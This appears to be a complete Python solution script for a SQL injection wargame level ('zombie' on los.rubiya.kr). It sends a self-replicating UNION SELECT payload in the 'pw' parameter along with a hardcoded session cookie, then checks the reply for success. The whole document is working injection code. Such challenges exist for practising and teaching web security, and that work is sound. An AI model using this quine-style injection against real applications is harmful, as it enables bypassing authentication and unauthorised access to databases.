import requests

url = 'https://los.rubiya.kr/chall/zombie_78238dee92f8ed0f508b0e9e00fc0e49.php'

payload = """'UNION SELECT CONCAT(s, CHAR(34), s, CHAR(34), ' AS s) AS t#') FROM (SELECT "'UNION SELECT CONCAT(s, CHAR(34), s, CHAR(34), ' AS s) AS t#') FROM (SELECT " AS s) AS t#"""

res = requests.get(url, params={
    'pw': payload
}, cookies={'PHPSESSID': 'u0hqtpiuo9hc0o4jrpfo4h76al'})

if "clear" in res.text.lower():
    print("> Success")